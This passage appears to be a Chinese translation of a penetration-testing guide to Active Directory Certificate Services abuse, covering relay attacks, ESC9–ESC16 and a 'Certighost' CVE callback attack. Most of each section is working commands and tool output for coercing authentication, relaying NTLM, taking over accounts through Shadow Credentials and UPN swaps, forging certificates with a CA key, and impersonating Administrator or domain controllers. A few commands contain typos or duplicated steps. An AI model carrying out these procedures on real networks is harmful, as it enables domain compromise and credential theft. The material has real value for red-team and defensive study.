#### <span class="translation-source-anchor" id="abuse-with-certify"></span>使用 Certify 进行滥用

```bash
## In the victim machine
# Prepare to send traffic to the compromised machine 445 port to 445 in the attackers machine
PortBender redirect 445 8445
rportfwd 8445 127.0.0.1 445
# Prepare a proxy that the attacker can use
socks 1080

## In the attackers
proxychains ntlmrelayx.py -t http://<AC Server IP>/certsrv/certfnsh.asp -smb2support --adcs --no-http-server

# Force authentication from victim to compromised machine with port forwards
execute-assembly C:\SpoolSample\SpoolSample\bin\Debug\SpoolSample.exe <victim> <compromised>
```

#### <span class="translation-source-anchor" id="abuse-with-certipy"></span>使用 [Certipy](https://github.com/ly4k/Certipy) 进行滥用

Certipy 默认根据 `Machine` 或 `User` 模板申请证书，具体取决于被中继的帐户名是否以 `$` 结尾。使用 `-template` 参数即可指定其他模板。

随后可使用 [PetitPotam](https://github.com/ly4k/PetitPotam) 等技术强制进行身份验证。对于域控制器，必须指定 `-template DomainController`。

```bash
certipy relay -ca ca.corp.local
Certipy v4.0.0 - by Oliver Lyak (ly4k)

[*] Targeting http://ca.corp.local/certsrv/certfnsh.asp
[*] Listening on 0.0.0.0:445
[*] Requesting certificate for 'CORP\\Administrator' based on the template 'User'
[*] Got certificate with UPN 'Administrator@corp.local'
[*] Certificate object SID is 'S-1-5-21-980154951-4172460254-2779440654-500'
[*] Saved certificate and private key to 'administrator.pfx'
[*] Exiting...
```

## <span class="translation-source-anchor" id="no-security-extension---esc9"></span>无安全扩展 - ESC9 <a href="#id-5485" id="id-5485"></a>

### <span class="translation-source-anchor" id="explanation-10"></span>说明

**`CT_FLAG_NO_SECURITY_EXTENSION`**（`0x80000`）是 **`msPKI-Enrollment-Flag`** 的一个值，称为 ESC9，它会从证书中省略 `szOID_NTDS_CA_SECURITY_EXT` SID 扩展。较早的 ESC9 示例依赖 KDC 兼容行为（`StrongCertificateBindingEnforcement=1`）或单独的弱 Schannel 映射途径。值 `1` 是一种**历史兼容性设置**，而非当前默认值：Microsoft 表示，KDC 覆盖设置自 2025 年 9 月 9 日的 Windows 安全更新起已不再受支持。在采用较早的操作方案前，请检查目标系统的实际更新状态和身份验证端点。<sup>[[7]](#references)</sup>另请参阅 [Microsoft 的推出指南](https://support.microsoft.com/en-us/servicing/os/windows-server/2022/05/kb5014754-certificate-based-authentication-changes-on-windows-domain-controllers)。

此标志的设置会在以下条件下变得重要：

- 在较旧且兼容的 KDC 上，有效的证书绑定策略允许此映射；或者，Schannel 端点通过 `CertificateMappingMethods` 位 `0x4` 单独启用 UPN 映射。
- 证书在 `msPKI-Enrollment-Flag` 设置中标记了 `CT_FLAG_NO_SECURITY_EXTENSION` 标志。
- 证书指定了任意客户端身份验证 EKU。
- 对任意账户拥有 `GenericWrite` 权限，以便攻陷其他账户。

### <span class="translation-source-anchor" id="abuse-scenario"></span>滥用场景

假设 `John@corp.local` 对 `Jane@corp.local` 拥有 `GenericWrite` 权限，目标是攻陷 `Administrator@corp.local`。`ESC9` 证书模板允许 `Jane@corp.local` 注册，并且其 `msPKI-Enrollment-Flag` 设置中配置了 `CT_FLAG_NO_SECURITY_EXTENSION` 标志。

首先，利用 Shadow Credentials 获取 `Jane` 的哈希，这要归功于 `John` 的 `GenericWrite` 权限：

```bash
certipy shadow auto -username John@corp.local -password Passw0rd! -account Jane
```

随后，将 `Jane` 的 `userPrincipalName` 修改为 `Administrator`，并有意省略域部分 `@corp.local`：

```bash
certipy account update -username John@corp.local -password Passw0rd! -user Jane -upn Administrator
```

此修改不会违反约束，因为 `Administrator@corp.local` 仍与 `Administrator` 的 `userPrincipalName` 不同。

接下来，以 `Jane` 的身份申请被标记为存在漏洞的 `ESC9` 证书模板：

```bash
certipy req -username jane@corp.local -hashes <hash> -ca corp-DC-CA -template ESC9
```

可以看到，证书中的 `userPrincipalName` 是 `Administrator`，且不包含任何“对象 SID”。

然后，将 `Jane` 的 `userPrincipalName` 恢复为原值 `Jane@corp.local`：

```bash
certipy account update -username John@corp.local -password Passw0rd! -user Jane -upn Jane@corp.local
```

现在，使用签发的证书尝试进行身份验证，会得到 `Administrator@corp.local` 的 NT 哈希。由于证书未指定域，命令必须包含 `-domain <domain>`：

```bash
certipy auth -pfx administrator.pfx -domain corp.local
```

## <span class="translation-source-anchor" id="weak-certificate-mappings---esc10"></span>弱证书映射 - ESC10

### <span class="translation-source-anchor" id="explanation-11"></span>说明

ESC10 通常涉及两种不同的证书映射策略。请查看实际处理相关身份验证的端点上的设置：

- Schannel 的 `CertificateMappingMethods`（位于 `HKEY_LOCAL_MACHINE\System\CurrentControlSet\Control\SecurityProviders\Schannel` 下）控制应用服务器上的 TLS 客户端证书映射。UPN 位为 `0x4`；在已更新的系统上，默认值为 `0x18`（`0x8 | 0x10`）。
- KDC 下的 `StrongCertificateBindingEnforcement`（位于 `HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Services\Kdc`）过去用于控制 Kerberos 证书绑定兼容性。值 `1` 并非可靠的当前默认值；Microsoft 已在 2025 年 9 月 9 日的 Windows 安全更新中结束了对这一覆盖设置的支持。该值的状态本身并不能说明 Schannel 的 UPN 映射情况。<sup>[[7]](#references)</sup>

**案例 1**

过去，当较旧的 KDC 遵循 `StrongCertificateBindingEnforcement=0` 时可能会出现这种情况；请确认更新级别，因为当前已安装补丁的系统不再支持此覆盖设置。

**案例 2**

当 Schannel 客户端证书终结点启用了 `CertificateMappingMethods` 的 UPN 位（`0x4`）时。此设置与 KDC 强绑定强制设置相互独立，并且仍需具备可用于注册的客户端身份验证证书，以及对所映射账户属性的有效控制。

### <span class="translation-source-anchor" id="abuse-case-1"></span>滥用案例 1

在 KDC 仍遵循 `StrongCertificateBindingEnforcement=0` 的旧部署中，控制账户的 `userPrincipalName` 可能构成通往另一账户的弱映射路径。必须分别核查所需的证书注册、映射、目标身份和身份验证是否成功；仅有 `GenericWrite` ACE 或注册表值，并不能证明账户已被接管。

例如，攻击者拥有对 `Jane@corp.local` 的 `GenericWrite` 权限，并试图攻陷 `Administrator@corp.local`。该流程与 ESC9 类似，可使用任意证书模板。

首先，利用 `GenericWrite`，通过 Shadow Credentials 获取 `Jane` 的哈希。

```bash
certipy shadow autho -username John@corp.local -p Passw0rd! -a Jane
```

随后，将 `Jane` 的 `userPrincipalName` 更改为 `Administrator`，并故意省略 `@corp.local` 部分，以避免违反约束。

```bash
certipy account update -username John@corp.local -password Passw0rd! -user Jane -upn Administrator
```

接着，以 `Jane` 的身份使用默认的 `User` 模板申请一张可用于客户端身份验证的证书。

```bash
certipy req -ca 'corp-DC-CA' -username Jane@corp.local -hashes <hash>
```

然后将 `Jane` 的 `userPrincipalName` 恢复为原值 `Jane@corp.local`。

```bash
certipy account update -username John@corp.local -password Passw0rd! -user Jane -upn Jane@corp.local
```

使用获取到的证书进行身份验证将得到 `Administrator@corp.local` 的 NT 哈希；由于证书中不包含域信息，因此必须在命令中指定域。

```bash
certipy auth -pfx administrator.pfx -domain corp.local
```

### <span class="translation-source-anchor" id="abuse-case-2"></span>滥用案例 2

当 `CertificateMappingMethods` 包含 `UPN` 位标志（`0x4`）时，拥有 `GenericWrite` 权限的账户 A 可以攻陷任何未设置 `userPrincipalName` 属性的账户 B，包括计算机账户和内置域管理员 `Administrator`。

此处的目标是攻陷 `DC$@corp.local`；首先利用 `GenericWrite`，通过 Shadow Credentials 获取 `Jane` 的哈希。

```bash
certipy shadow auto -username John@corp.local -p Passw0rd! -account Jane
```

随后将 `Jane` 的 `userPrincipalName` 设置为 `DC$@corp.local`。

```bash
certipy account update -username John@corp.local -password Passw0rd! -user Jane -upn 'DC$@corp.local'
```

以 `Jane` 的身份使用默认的 `User` 模板申请一张用于客户端身份验证的证书。

```bash
certipy req -ca 'corp-DC-CA' -username Jane@corp.local -hashes <hash>
```

完成此流程后，将 `Jane` 的 `userPrincipalName` 恢复为原值。

```bash
certipy account update -username John@corp.local -password Passw0rd! -user Jane -upn 'Jane@corp.local'
```

要通过 Schannel 进行身份验证，请使用 Certipy 的 `-ldap-shell` 选项；身份验证成功后会显示为 `u:CORP\DC$`。

```bash
certipy auth -pfx dc.pfx -dc-ip 172.16.126.128 -ldap-shell
```

通过 LDAP shell，`set_rbcd` 等命令可用于发起基于资源的约束委派（RBCD）攻击，从而可能攻陷域控制器。

```bash
certipy auth -pfx dc.pfx -dc-ip 172.16.126.128 -ldap-shell
```

此漏洞还会影响任何缺少 `userPrincipalName` 或其值与 `sAMAccountName` 不匹配的用户帐户。默认的 `Administrator@corp.local` 因拥有较高的 LDAP 权限且默认没有 `userPrincipalName`，是一个主要目标。

## <span class="translation-source-anchor" id="relaying-ntlm-to-icpr---esc11"></span>将 NTLM 中继到 ICPR - ESC11

### <span class="translation-source-anchor" id="explanation-12"></span>说明

如果 CA 服务器未配置 `IF_ENFORCEENCRYPTICERTREQUEST`，就可以通过 RPC 服务在不进行签名的情况下发起 NTLM 中继攻击。[此处参考](https://blog.compass-security.com/2022/11/relaying-to-ad-certificate-services-over-rpc/)。<sup>[[10]](#references)</sup>

你可以使用 `certipy` 枚举是否已禁用 `Enforce Encryption for Requests`，certipy 会显示 `ESC11` 漏洞。

```bash
$ certipy find -u <user>@domain.local -p 'password' -dc-ip 192.168.100.100 -stdout
Certipy v4.0.0 - by Oliver Lyak (ly4k)

Certificate Authorities
  0
    CA Name                             : DC01-CA
    DNS Name                            : DC01.domain.local
    Certificate Subject                 : CN=DC01-CA, DC=domain, DC=local
    ....
    Enforce Encryption for Requests     : Disabled
    ....
    [!] Vulnerabilities
      ESC11                             : Encryption is not enforced for ICPR requests and Request Disposition is set to Issue

```

### <span class="translation-source-anchor" id="abuse-scenario-1"></span>滥用场景

需要设置一个中继服务器：

```bash
$ certipy relay -target 'rpc://DC01.domain.local' -ca 'DC01-CA' -dc-ip 192.168.100.100
Certipy v4.7.0 - by Oliver Lyak (ly4k)

[*] Targeting rpc://DC01.domain.local (ESC11)
[*] Listening on 0.0.0.0:445
[*] Connecting to ncacn_ip_tcp:DC01.domain.local[135] to determine ICPR stringbinding
[*] Attacking user 'Administrator@DOMAIN'
[*] Template was not defined. Defaulting to Machine/User
[*] Requesting certificate for user 'Administrator' with template 'User'
[*] Requesting certificate via RPC
[*] Successfully requested certificate
[*] Request ID is 10
[*] Got certificate with UPN 'Administrator@domain.local'
[*] Certificate object SID is 'S-1-5-21-1597581903-3066826612-568686062-500'
[*] Saved certificate and private key to 'administrator.pfx'
[*] Exiting...
```

注意：对于域控制器，必须在 DomainController 中指定 `-template`。

或者使用 [sploutchy 的 impacket 分支](https://github.com/sploutchy/impacket)：

```bash
$ ntlmrelayx.py -t rpc://192.168.100.100 -rpc-mode ICPR -icpr-ca-name DC01-CA -smb2support
```

## <span class="translation-source-anchor" id="shell-access-to-adcs-ca-with-yubihsm---esc12"></span>通过 YubiHSM 获取 ADCS CA 的 Shell 访问权限 - ESC12

### <span class="translation-source-anchor" id="explanation-13"></span>说明

管理员可以将证书颁发机构配置为将密钥存储在外部设备上，例如“Yubico YubiHSM2”。

如果 USB 设备通过 USB 端口连接到 CA 服务器，或者在 CA 服务器为虚拟机时连接到 USB 设备服务器，则需要提供身份验证密钥（有时称为“密码”），密钥存储提供程序才能在 YubiHSM 中生成和使用密钥。

此密钥/密码以明文形式存储在注册表的 `HKEY_LOCAL_MACHINE\SOFTWARE\Yubico\YubiHSM\AuthKeysetPassword` 下。

请参阅[此处](https://pkiblog.knobloch.info/esc12-shell-access-to-adcs-ca-with-yubihsm)。<sup>[[11]](#references)</sup>

### <span class="translation-source-anchor" id="abuse-scenario-2"></span>滥用场景

如果获得 Shell 访问权限时，CA 的私钥存储在物理 USB 设备上，则可以恢复该密钥。

首先，需要获取 CA 证书（这是公开的），然后：

```cmd
# import it to the user store with CA certificate
$ certutil -addstore -user my <CA certificate file>

# Associated with the private key in the YubiHSM2 device
$ certutil -csp "YubiHSM Key Storage Provider" -repairstore -user my <CA Common Name>
```

最后，使用 certutil `-sign` 命令，利用 CA 证书及其私钥伪造任意新证书。

## <span class="translation-source-anchor" id="oid-group-link-abuse---esc13"></span>OID 组链接滥用 - ESC13

### <span class="translation-source-anchor" id="explanation-14"></span>说明

`msPKI-Certificate-Policy` 属性允许将颁发策略添加到证书模板中。负责颁发策略的 `msPKI-Enterprise-Oid` 对象可以在 PKI OID 容器的 Configuration Naming Context（CN=OID,CN=Public Key Services,CN=Services）中找到。可以使用此对象的 `msDS-OIDToGroupLink` 属性将策略关联到 AD 组，使系统能够像授权组成员一样授权出示该证书的用户。[此处参考](https://posts.specterops.io/adcs-esc13-abuse-technique-fda4272fbd53)。<sup>[[12]](#references)</sup>

换句话说，当用户有权注册证书，且该证书链接到某个 OID 组时，用户可以继承该组的权限。

使用 [Check-ADCSESC13.ps1](https://github.com/JonasBK/Powershell/blob/master/Check-ADCSESC13.ps1) 查找 OIDToGroupLink：

```bash
Enumerating OIDs
------------------------
OID 23541150.FCB720D24BC82FBD1A33CB406A14094D links to group: CN=VulnerableGroup,CN=Users,DC=domain,DC=local

OID DisplayName: 1.3.6.1.4.1.311.21.8.3025710.4393146.2181807.13924342.9568199.8.4253412.23541150
OID DistinguishedName: CN=23541150.FCB720D24BC82FBD1A33CB406A14094D,CN=OID,CN=Public Key Services,CN=Services,CN=Configuration,DC=domain,DC=local
OID msPKI-Cert-Template-OID: 1.3.6.1.4.1.311.21.8.3025710.4393146.2181807.13924342.9568199.8.4253412.23541150
OID msDS-OIDToGroupLink: CN=VulnerableGroup,CN=Users,DC=domain,DC=local
------------------------
Enumerating certificate templates
------------------------
Certificate template VulnerableTemplate may be used to obtain membership of CN=VulnerableGroup,CN=Users,DC=domain,DC=local

Certificate template Name: VulnerableTemplate
OID DisplayName: 1.3.6.1.4.1.311.21.8.3025710.4393146.2181807.13924342.9568199.8.4253412.23541150
OID DistinguishedName: CN=23541150.FCB720D24BC82FBD1A33CB406A14094D,CN=OID,CN=Public Key Services,CN=Services,CN=Configuration,DC=domain,DC=local
OID msPKI-Cert-Template-OID: 1.3.6.1.4.1.311.21.8.3025710.4393146.2181807.13924342.9568199.8.4253412.23541150
OID msDS-OIDToGroupLink: CN=VulnerableGroup,CN=Users,DC=domain,DC=local
------------------------
```

### <span class="translation-source-anchor" id="abuse-scenario-3"></span>滥用场景

查找用户权限，可使用 `certipy find` 或 `Certify.exe find /showAllPermissions`。

如果 `John` 有权注册 `VulnerableTemplate`，该用户就可以继承 `VulnerableGroup` 组的权限。

只需指定模板，即可获取带有 OIDToGroupLink 权限的证书。

```bash
certipy req -u "John@domain.local" -p "password" -dc-ip 192.168.100.100 -target "DC01.domain.local" -ca 'DC01-CA' -template 'VulnerableTemplate'
```

## <span class="translation-source-anchor" id="explicit-certificate-mapping-abuse--esc14"></span>滥用显式证书映射 — ESC14

### <span class="translation-source-anchor" id="explanation-15"></span>说明

https://github.com/ly4k/Certipy/wiki/06-%E2%80%90-Privilege-Escalation#esc14-weak-explicit-certificate-mapping 中的说明非常详尽。以下引用原文。<sup>[[14]](#references)</sup>

ESC14 针对“弱显式证书映射”所引发的漏洞，主要涉及对 Active Directory 用户或计算机帐户上的 `altSecurityIdentities` 属性的滥用或不安全配置。此多值属性允许管理员手动将 X.509 证书关联到 AD 帐户，以用于身份验证。设置这些显式映射后，它们可以覆盖默认的证书映射逻辑。默认逻辑通常依赖证书 SAN 中的 UPN 或 DNS 名称，或安全扩展 `szOID_NTDS_CA_SECURITY_EXT` 中嵌入的 SID。

当用于在 `altSecurityIdentities` 属性中标识证书的字符串值过于宽泛、容易猜测、依赖非唯一证书字段，或使用易于伪造的证书组件时，就会形成“弱”映射。如果攻击者能够获取或制作一张证书，其属性与特权帐户的此类弱显式映射相匹配，就可以使用该证书通过身份验证并冒充该帐户。

可能较弱的 `altSecurityIdentities` 映射字符串示例包括：

- 仅按常见的主题通用名称 (CN) 进行映射：例如 `X509:<S>CN=SomeUser`。攻击者可能能够从安全性较低的来源获取具有此 CN 的证书。
- 使用过于通用的颁发者可分辨名称 (DN) 或主题 DN，且没有通过特定序列号或主题密钥标识符等进一步限定：例如 `X509:<I>CN=SomeInternalCA<S>CN=GenericUser`。
- 采用其他可预测模式或非加密标识符；攻击者可能能够在其可合法获取或伪造的证书中满足这些条件（例如，攻击者已攻陷 CA，或发现了类似 ESC1 中的易受攻击模板）。

`altSecurityIdentities` 属性支持多种映射格式，例如：

- `X509:<I>IssuerDN<S>SubjectDN`（按完整颁发者和主题 DN 映射）
- `X509:<SKI>SubjectKeyIdentifier`（按证书的主题密钥标识符扩展值映射）
- `X509:<SR>SerialNumberBackedByIssuerDN`（按序列号映射，隐式以颁发者 DN 限定）——这不是标准格式，通常使用 `<I>IssuerDN<SR>SerialNumber`。
- `X509:<RFC822>EmailAddress`（按 SAN 中的 RFC822 名称映射，通常为电子邮件地址）
- `X509:<SHA1-PUKEY>Thumbprint-of-Raw-PublicKey`（按证书原始公钥的 SHA1 哈希映射——通常较安全）

这些映射的安全性取决于映射中使用的标识符。Microsoft 将基于电子邮件或主题名称（包括 `X509:<RFC822>`）的映射归类为**弱映射**。在完全强制模式下，没有强映射的证书会被拒绝；2025 年 9 月的 Windows 安全更新移除了返回兼容模式的选项。因此，单凭弱映射并不能构成当前可靠的冒充途径。评估弱映射情形之前，请检查域控制器的实际补丁级别及其证书映射行为。对 `altSecurityIdentities` 的写入权限是另一条线索：拥有适当受信任证书的攻击者可能能够添加**强**显式映射，但这取决于有效权限和证书验证。请参阅 [Microsoft KB5014754](https://support.microsoft.com/en-us/servicing/os/windows-server/2022/05/kb5014754-certificate-based-authentication-changes-on-windows-domain-controllers) 和 [ESC14 研究](https://specterops.io/blog/2024/02/28/adcs-esc14-abuse-technique/)。

证书身份验证失败也需要诊断：即使证书本身仍然有效，目标账户已禁用或密码已过期也可能导致无法登录。

### <span class="translation-source-anchor" id="abuse-scenario-4"></span>滥用场景

ESC14 针对 Active Directory (AD) 中的**显式证书映射**，具体来说是 `altSecurityIdentities` 属性。如果设置了此属性（无论是出于设计还是配置错误），攻击者就可以出示与映射相符的证书来冒充账户。

#### <span class="translation-source-anchor" id="scenario-a-attacker-can-write-to-altsecurityidentities"></span>场景 A：攻击者可以写入 `altSecurityIdentities`

 **前提条件**：攻击者拥有对目标账户的 `altSecurityIdentities` 属性的写入权限，或拥有在目标 AD 对象上授予该权限的权限，具体包括以下权限之一：  
- 写入属性 `altSecurityIdentities`  
- 写入属性 `Public-Information`  
- 写入属性（所有属性）  
- `WriteDACL`  
- `WriteOwner`*  
- `GenericWrite`  
- `GenericAll`  
- 所有者*。
#### <span class="translation-source-anchor" id="scenario-b-target-has-weak-mapping-via-x509rfc822-email"></span>场景 B：目标通过 X509RFC822（电子邮件）进行弱映射

- **历史性/有条件的前提条件**：目标在 `altSecurityIdentities` 中配置了弱 X509RFC822 映射，攻击者可以编辑证书申请者的 `mail` 属性， 并且适用的证书模板会将该电子邮件地址包含在客户端身份验证证书中，且不存在冲突的 SID 绑定。身份验证还要求环境仍接受弱映射；完全强制模式会拒绝仅有弱映射的证书。仅拥有 `mail` 属性的写入权限只是一个线索。
#### <span class="translation-source-anchor" id="scenario-c-target-has-x509issuersubject-mapping"></span>场景 C：目标具有 X509IssuerSubject 映射

- **前提条件**：目标在 `altSecurityIdentities` 中配置了弱 X509IssuerSubject 显式映射。攻击者可以在受害者主体上设置 `cn` 或 `dNSHostName` 属性，使其与目标 X509IssuerSubject 映射中的主题相匹配。然后，攻击者可以以受害者身份申请证书，并使用该证书以目标身份进行身份验证。
#### <span class="translation-source-anchor" id="scenario-d-target-has-x509subjectonly-mapping"></span>场景 D：目标具有 X509SubjectOnly 映射

- **前提条件**：目标在 `altSecurityIdentities` 中配置了较弱的 X509SubjectOnly 显式映射。攻击者可以设置受害者主体的 `cn` 或 `dNSHostName` 属性，使其与目标 X509SubjectOnly 映射的主题相匹配。随后，攻击者可以冒充受害者申请证书，并使用该证书以目标身份进行身份验证。
### <span class="translation-source-anchor" id="concrete-operations"></span>具体操作
#### <span class="translation-source-anchor" id="scenario-a"></span>场景 A

申请证书模板 `Machine` 的证书

```bash
.\Certify.exe request /ca:<ca> /template:Machine /machine
```

 保存并转换证书

```bash
certutil -MergePFX .\esc13.pem .\esc13.pfx
```

 进行身份验证（使用证书）

```bash
.\Rubeus.exe asktgt /user:<user> /certificate:C:\esc13.pfx /nowrap
```

清理（可选）

```bash
Remove-AltSecIDMapping -DistinguishedName "CN=TargetUserA,CN=Users,DC=external,DC=local" -MappingString "X509:<I>DC=local,DC=external,CN=external-EXTCA01-CA<SR>250000000000a5e838c6db04f959250000006c"
```

有关各种攻击场景的具体攻击方法，请参阅：[adcs-esc14-abuse-technique](https://posts.specterops.io/adcs-esc14-abuse-technique-333a004dc2b9#aca0)。<sup>[[13]](#references)</sup>

## <span class="translation-source-anchor" id="ekuwu-application-policiescve-2024-49019---esc15"></span>EKUwu 应用程序策略（CVE-2024-49019）- ESC15

### <span class="translation-source-anchor" id="explanation-16"></span>说明

[ESC15 原始研究](https://trustedsec.com/blog/ekuwu-not-just-another-ad-cs-esc)说明，在申请 V1 模板时提供的应用程序策略，如何能够覆盖 **未打补丁的颁发 CA**上配置的扩展密钥用法。<sup>[[15]](#references)</sup>候选对象还需要一个已发布且可申请的模板，该模板允许所需的主体/请求属性，且没有会阻止签发的审批或签名要求。仅有申请权限并不能证明漏洞可被利用。使用证书请求代理还可能需要合适的第二个模板以及申请代理限制；在声称存在此攻击路径前，请确认 CA 的补丁状态和签发结果。

### <span class="translation-source-anchor" id="abuse-7"></span>滥用

[Certipy 权限提升文档](https://github.com/ly4k/Certipy/wiki/06-%E2%80%90-Privilege-Escalation#esc15-arbitrary-application-policy-injection-in-v1-templates-cve-2024-49019-ekuwu)中包含更详细的使用示例。<sup>[[14]](#references)</sup>


如果 CA 未打补丁，Certipy 的 `find` 命令有助于识别可能易受 ESC15 影响的 V1 模板。

```bash
certipy find -username cccc@aaa.htb -password aaaaaa -dc-ip 10.0.0.100
```

#### <span class="translation-source-anchor" id="scenario-a-direct-impersonation-via-schannel"></span>场景 A：通过 Schannel 直接冒充

**步骤 1：申请证书，注入“客户端身份验证”应用程序策略和目标 UPN。** 攻击者 `attacker@corp.local` 使用允许申请者提供主题的“WebServer”V1 模板，针对 `administrator@corp.local`。

```bash
certipy req \
    -u 'attacker@corp.local' -p 'Passw0rd!' \
    -dc-ip '10.0.0.100' -target 'CA.CORP.LOCAL' \
    -ca 'CORP-CA' -template 'WebServer' \
    -upn 'administrator@corp.local' -sid 'S-1-5-21-...-500' \
    -application-policies 'Client Authentication'
```

- `-template 'WebServer'`：易受攻击的 V1 模板，设置为“申请者提供主题”。
- `-application-policies 'Client Authentication'`：将 OID `1.3.6.1.5.5.7.3.2` 注入 CSR 的应用程序策略扩展。
- `-upn 'administrator@corp.local'`：在 SAN 中设置 UPN，以便冒充目标。

**步骤 2：使用获取的证书通过 Schannel (LDAPS) 进行身份验证。**

```bash
certipy auth -pfx 'administrator.pfx' -dc-ip '10.0.0.100' -ldap-shell
```

#### <span class="translation-source-anchor" id="scenario-b-pkinitkerberos-impersonation-via-enrollment-agent-abuse"></span>场景 B：通过滥用注册代理进行 PKINIT/Kerberos 冒充

**步骤 1：从 V1 模板申请证书（该模板启用了“申请者提供主题名称”），并注入“证书申请代理”应用策略。** 此证书供攻击者（`attacker@corp.local`）使用，使其成为注册代理。此处未为攻击者自身身份指定 UPN，因为目标是获得代理权限。

```bash
certipy req \
    -u 'attacker@corp.local' -p 'Passw0rd!' \
    -dc-ip '10.0.0.100' -target 'CA.CORP.LOCAL' \
    -ca 'CORP-CA' -template 'WebServer' \
    -application-policies 'Certificate Request Agent'
```

- `-application-policies 'Certificate Request Agent'`：注入 OID `1.3.6.1.4.1.311.20.2.1`。

**步骤 2：使用“代理”证书代表目标特权用户申请证书。** 此步骤类似 ESC3，使用步骤 1 中获得的证书作为代理证书。

```bash
certipy req \
    -u 'attacker@corp.local' -p 'Passw0rd!' \
    -dc-ip '10.0.0.100' -target 'CA.CORP.LOCAL' \
    -ca 'CORP-CA' -template 'User' \
    -pfx 'attacker.pfx' -on-behalf-of 'CORP\Administrator'
```

**步骤 3：使用“代表他人”证书以特权用户身份进行身份验证。**

```bash
certipy auth -pfx 'administrator.pfx' -dc-ip '10.0.0.100'
```

## <span class="translation-source-anchor" id="security-extension-disabled-on-ca-globally-esc16"></span>CA 上已禁用安全扩展（全局）-ESC16

### <span class="translation-source-anchor" id="explanation-17"></span>说明

**ESC16（通过缺少 szOID_NTDS_CA_SECURITY_EXT 扩展实现权限提升）** 指 CA 级别抑制 **szOID_NTDS_CA_SECURITY_EXT** SID 扩展。这是一个配置指标，并不能证明证书能够以其他帐户的身份进行身份验证。要实现冒充，还需要控制相关帐户属性或映射、可供申请的客户端身份验证模板，以及实际域控制器或服务所接受的证书映射路径。处于完全强制模式的已修补 KDC 会拒绝没有 SID 扩展的证书，除非这些证书具有其他强映射；下方仅使用 UPN 的 Kerberos 操作流程适用于仍接受弱映射的旧版或兼容模式 KDC。请参阅 [Microsoft 的证书映射与强制实施指南](https://support.microsoft.com/en-us/servicing/os/windows-server/2022/05/kb5014754-certificate-based-authentication-changes-on-windows-domain-controllers)。

你也可以参阅本文，进一步了解详细原理：https://medium.com/@muneebnawaz3849/ad-cs-esc16-misconfiguration-and-exploitation-9264e022a8c6<sup>[[16]](#references)</sup>

### <span class="translation-source-anchor" id="abuse-8"></span>滥用

以下仅使用 UPN 的 Kerberos 历史示例基于 [Certipy 的 ESC16 文档](https://github.com/ly4k/Certipy/wiki/06-%E2%80%90-Privilege-Escalation#esc16-security-extension-disabled-on-ca-globally)。此方法要求 KDC 仍接受由此产生的弱映射；在 2025 年 9 月 9 日 Windows 安全更新之后，`StrongCertificateBindingEnforcement=1` 已不再是受支持的覆盖设置。<sup>[[14]](#references)</sup>

要确定 Active Directory 证书服务（AD CS）环境是否容易受到 **ESC16** 攻击

```bash
certipy find -u 'attacker@corp.local' -p '' -dc-ip 10.0.0.100 -stdout -vulnerable
```

**步骤 1：读取受害者帐户的初始 UPN（可选，用于还原）。**


```bash
certipy account \
    -u 'attacker@corp.local' -p 'Passw0rd!' \
    -dc-ip '10.0.0.100' -user 'victim' \
    read
```

**步骤 2：将受害者帐户的 UPN 更新为目标管理员的 `sAMAccountName`。**

```bash
certipy account \
    -u 'attacker@corp.local' -p 'Passw0rd!' \
    -dc-ip '10.0.0.100' -upn 'administrator' \
    -user 'victim' update
```

**步骤 3：（如有需要）获取“受害者”帐户的凭据（例如，通过 Shadow Credentials）。**

```shell
certipy shadow \
    -u 'attacker@corp.local' -p 'Passw0rd!' \
    -dc-ip '10.0.0.100' -account 'victim' \
    auto
```

**步骤 4：在配置了 ESC16 的 CA 上，使用“受害者”用户身份，从该帐户有权申请的客户端身份验证模板（例如“用户”）申请证书。** CA 会从颁发的证书中省略 SID 安全扩展， 但这本身并不能建立可用的身份验证映射。设置 Kerberos 凭据缓存环境变量（shell 命令）：

```bash
export KRB5CCNAME=victim.ccache
```

然后请求证书：

```bash
certipy req \
    -k -dc-ip '10.0.0.100' \
    -target 'CA.CORP.LOCAL' -ca 'CORP-CA' \
    -template 'User'
```

**步骤 5：还原“受害者”帐户的 UPN。**

```bash
certipy account \
    -u 'attacker@corp.local' -p 'Passw0rd!' \
    -dc-ip '10.0.0.100' -upn 'victim@corp.local' \
    -user 'victim' update
```

**步骤 6：在接受这种弱映射的旧版或兼容模式 KDC 上，以目标管理员身份进行身份验证。**

```bash
certipy auth \
    -dc-ip '10.0.0.100' -pfx 'administrator.pfx' \
    -username 'administrator' -domain 'corp.local'
```

## <span class="translation-source-anchor" id="rogue-ldaplsa-chase-callback-identity-substitution-certighost--cve-2026-54121"></span>流氓 LDAP/LSA 追踪回调身份替换（Certighost / CVE-2026-54121）

### <span class="translation-source-anchor" id="explanation-18"></span>说明

**Certighost** 利用了一个 **AD CS 注册追踪/回调路径**，在该路径中，CA 信任请求者提供的请求属性，以确定应写入已颁发证书的身份。在公开的 PoC 中，特制请求包含：<sup>[[1]](#references)[[2]](#references)</sup>

- **`cdc`**：由攻击者控制、CA 将连接的主机/IP
- **`rmd`**：要冒充的**目标域控制器 DNS 名称**

如果 CA 遵循该追踪流程，它将通过 **SMB/LSA (`445`)** 和 **LDAP (`389`)** 连接到攻击者。攻击者使用一个**真实的计算机帐户**（通常通过默认的 **`ms-DS-MachineAccountQuota`** 创建），使回调会话以有效的域主体进行身份验证，但流氓服务会返回**目标 DC** 的身份属性：

- `sAMAccountName`
- `objectSid` / SID
- `dNSHostName`

如果 CA **未以加密方式将返回的身份绑定到经过身份验证的回调主体**，即使会话是以攻击者控制的计算机帐户进行身份验证的，它也可能为**域控制器**颁发证书。从概念上说，这与 **Certifried** 不同：攻击者不是改写 `dNSHostName` 等 AD 属性，而是**在 CA 回调解析期间替换身份数据**。<sup>[[2]](#references)</sup>

**有用的前提条件：**

- 低权限的**域凭据**
- 能够**创建或重用计算机帐户**
- 从 **CA** 到攻击者控制的**端口 `389` 和 `445`** 的网络连通性
- 存在漏洞/未修补的 CA 请求路径（Microsoft 于 **2026 年 7 月 14 日** 发布的更新增加了针对 **`cdc`** 的 DC 验证，以及**已解析 SID 比较**）

由此生成的 **`.pfx`** 可用于 **PKINIT**，生成 **`.ccache`**；在已发布的 PoC 流程中，还可获得**目标 DC 的 NT 哈希**， 这通常足以**完全攻陷域**。

### <span class="translation-source-anchor" id="abuse-9"></span>滥用

公开的 PoC 会自动执行整个攻击链：<sup>[[1]](#references)</sup>

1. 创建或重用攻击者控制的**计算机帐户**。
2. 在 `389` 和 `445` 端口启动**流氓 LDAP 和 SMB/LSA 监听器**。
